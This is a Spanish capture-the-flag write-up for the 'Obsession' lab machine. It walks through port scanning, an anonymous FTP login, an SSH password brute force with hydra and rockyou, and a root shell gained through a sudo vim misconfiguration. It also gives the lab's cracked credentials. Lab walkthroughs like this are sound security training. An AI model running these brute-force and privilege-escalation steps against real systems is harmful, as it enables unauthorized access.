# Obsession — Writeup

## 1. Reconocimiento (Nmap)

Ip objetivo: 172.17.0.2

Escaneo rápido de puertos:

```
sudo nmap -T5 -sS -p- 172.17.0.2
```

**Resultado:**

|Puerto|Servicio|
|---|---|
|21/tcp|ftp|
|22/tcp|ssh|
|80/tcp|http|

## 2. Enumeración web

El servicio HTTP muestra una página inicial que enlaza a una segunda página. Nada relevante a simple vista, salvo un detalle interesante: **se repite el mismo nombre de usuario en todo el sitio**.

![Primera pagina](Primera pagina.png)
![Segunda pagina](Segunda pagina.png)

## 3. FTP anónimo

El puerto FTP permite login anónimo:

```
ftp 172.17.0.2
Name: anonymous
Password: (vacío)
230 Login successful.
```

Listado de archivos disponibles:

```
-rw-r--r--    1 0        0             667 Jun 18  2024 chat-gonza.txt
-rw-r--r--    1 0        0             315 Jun 18  2024 pendientes.txt
```

Se descargan ambos con `get`.

### Contenido de `pendientes.txt`

```
1. Comprar el Voucher de la certificación eJPTv2 cuanto antes!
2. Aumentar el precio de mis asesorías online en la Web!
3. Terminar mi laboratorio vulnerable para la plataforma Dockerlabs!
4. Cambiar algunas configuraciones de mi equipo, creo que tengo ciertos
   permisos habilitados que no son del todo seguros...
```

### Contenido de `chat-gonza.txt`

```
[16:21, 16/6/2024] Gonza: pero en serio es tan guapa esa tal Nágore como dices?
[16:28, 16/6/2024] Russoski: es una auténtica princesa pff, le he hecho hasta un vídeo y todo, lo tengo ya subido y tengo la URL guardada
[16:29, 16/6/2024] Russoski: en mi ordenador en una ruta segura, ahora cuando quedemos te lo muestro si quieres
[21:52, 16/6/2024] Gonza: buah la verdad tenías razón eh, es hermosa esa chica, del 9 no baja
[21:53, 16/6/2024] Gonza: por cierto buen entreno el de hoy en el gym, noto los brazos bastante hinchados, así sí
[22:36, 16/6/2024] Russoski: te lo dije, ya sabes que yo tengo buenos gustos para estas cosas xD, y sí buen training hoy
```

Nada explotable directamente, pero se confirma el usuario **russoski** y una pista temática (el "video" mencionado).

## 4. Fuerza bruta SSH (Hydra + SecLists)

Con el usuario `russoski` confirmado, se ataca el puerto SSH:

```
hydra -l russoski -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt ssh://172.17.0.2
```

> Ruta de rockyou.txt si se instala vía `yay`: `/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt`

**Credenciales encontradas:**

```
login: russoski
password: iloveme
```

## 5. Acceso SSH

```
ssh russoski@172.17.0.2
```

Acceso concedido. No se encuentra nada relevante navegando el home del usuario, así que se revisan privilegios sudo.

## 6. Escalada de privilegios

```
sudo -l
```

**Resultado:**

```
User russoski may run the following commands on 33f2695f9de6:
    (root) NOPASSWD: /usr/bin/vim
```

`vim` puede ejecutarse como root sin contraseña — vector clásico de GTFOBins.

Se ejecuta `sudo vim` y desde el editor:

```
:shell
```

Esto abre una shell como **root**.

## 7. Flag / Hallazgo final

Ya como root, se revisa el home de `russoski`:

```
root@33f2695f9de6:~# ls
Video-Nagore-Fernandez.txt
```

Archivo consistente con la pista dejada en el chat de FTP (la "ruta segura" donde Russoski guardaba el video).

---

## Recursos usados

- GTFOBins — vim: https://gtfobins.org/gtfobins/view/#shell